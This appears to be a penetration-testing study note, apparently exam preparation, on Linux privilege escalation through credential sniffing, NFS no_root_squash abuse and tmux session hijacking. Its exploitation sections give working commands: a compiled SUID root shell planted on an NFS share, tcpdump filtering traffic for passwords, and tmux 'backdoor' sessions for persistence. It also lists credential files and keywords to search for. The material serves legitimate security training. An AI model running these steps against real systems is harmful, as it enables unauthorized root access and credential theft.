```markdown
---
tags:
  - cpts
  - penetration-testing
  - miscellaneous-techniques
date: "2023-10-19"
status: complete
difficulty: intermediate
---

# Miscellaneous Techniques

> **🎯 Objective:** Learn additional Linux privilege escalation techniques including traffic capture, NFS exploitation, and tmux session hijacking.

---

## 📋 Overview

Additional Linux privilege escalation techniques such as network sniffing for credentials, weak NFS privileges, and tmux session hijacking to cover comprehensive privilege escalation scenarios.

**Key Concepts:**
- Network Sniffing
- NFS Exploitation
- Tmux Session Hijacking

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
which tcpdump wireshark tshark
ps aux | grep tmux
mount | grep nfs
showmount -e target_ip
cat /etc/exports
```

### Service-Specific Enumeration
```bash
# Check for running tmux processes and sockets
ps aux | grep tmux
find / -name "*tmux*" 2>/dev/null

# NFS exports enumeration
showmount -e target_ip
cat /etc/exports | grep "no_root_squash"
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Weak NFS exports with `no_root_squash` option | Allows privilege escalation to root | High |
| Running tmux sessions with weak permissions | Enables session hijacking and privilege escalation | Medium |
| Network traffic capture capabilities available | Reveals cleartext credentials and sensitive data | High |

### Misconfiguration Checklist
- [ ] Weak NFS exports (`no_root_squash` option)
- [ ] Running tmux sessions with insecure socket permissions
- [ ] Available network traffic capture tools (tcpdump, wireshark)

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Network Sniffing for Credentials
```bash
# Capture network traffic
tcpdump -i any -w capture.pcap

# Real-time credential hunting
tcpdump -i any -A | grep -E "(password|user|login|auth)"

# Extract credentials from pcap file
python net-creds.py capture.pcap
```

### Attack Vector 2: NFS Privilege Escalation
```bash
# Create SUID shell on attacker machine (as root)
cat > shell.c << EOF
#include <stdio.h>
#include <sys/types.h>
#include <unistd.h>
#include <stdlib.h>

int main(void) {
    setuid(0); setgid(0); system("/bin/bash");
}
EOF

gcc shell.c -o shell

# Mount NFS share on attacker machine (as root)
sudo mount -t nfs target_ip:/tmp /mnt

# Copy shell and set SUID
sudo cp shell /mnt/
sudo chmod u+s /mnt/shell

# Execute SUID shell on target
./shell  # Now running as root
```

### Attack Vector 3: Tmux Session Hijacking
```bash
# Find tmux sessions
ps aux | grep tmux
ls -la /tmp/tmux-*

# Attach to existing session
tmux attach-session -t session_name

# Create hijackable session (for persistence)
tmux -S /tmp/shared new -s backdoor
chown root:group /tmp/shared

# Hijack as group member
tmux -S /tmp/shared attach
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Tmux session hijacking for privilege escalation
tmux list-sessions
tmux attach-session -t session_name

# NFS exploitation to gain root access
sudo mount -t nfs target_ip:/tmp /mnt
cp shell /mnt/
chmod u+s /mnt/shell
./shell  # Now running as root
```

### Persistence & Lateral Movement
```bash
# Create persistent tmux sessions for long-term access
tmux new-session -s backdoor

# Use NFS shares to move files between systems
sudo mount -t nfs target_ip:/path/to/share /mnt
cp sensitive_file /mnt/
```

---

## 🗺️ Exam Mental Model

```text
Miscellaneous Techniques
├── Network Sniffing
│   ├── tcpdump
│   └── net-creds.py
├── NFS Exploitation
│   ├── showmount -e target_ip
│   ├── /etc/exports
│   └── SUID shell upload
└── Tmux Session Hijacking
    ├── ps aux | grep tmux
    ├── ls -la /tmp/tmux-*
    └── tmux attach-session -t session_name
```

> [!SUCCESS] Miscellaneous Techniques Rule of Thumb
> Always check for network traffic capture capabilities, weak NFS configurations, and insecure tmux sessions.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Network Sniffing | Monitor network traffic with IDS/IPS | Use encrypted protocols (HTTPS, SSH) |
| Weak NFS Privileges | Audit NFS exports for `no_root_squash` | Restrict NFS access to trusted hosts only |
| Tmux Session Hijacking | Check tmux socket permissions | Secure tmux sessions with proper ownership and permissions |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Network sniffing can reveal cleartext credentials.
> 2. Weak NFS configurations allow privilege escalation to root.
> 3. Tmux session hijacking provides persistent access.

---

## 🔗 Related Topics

- [[Linux Privilege Escalation]]
- [[Network Security]]
- [[File System Exploitation]]

---

## 🧪 Practice

- [ ] HTB Room: Miscellaneous Techniques
- [ ] CTF Challenge: Capture the Flag - Network Sniffing
- [ ] Reproduce NFS exploitation manually without tools
```

This structured Markdown document covers all the essential aspects of miscellaneous techniques for penetration testing, including network sniffing, NFS exploitation, and tmux session hijacking.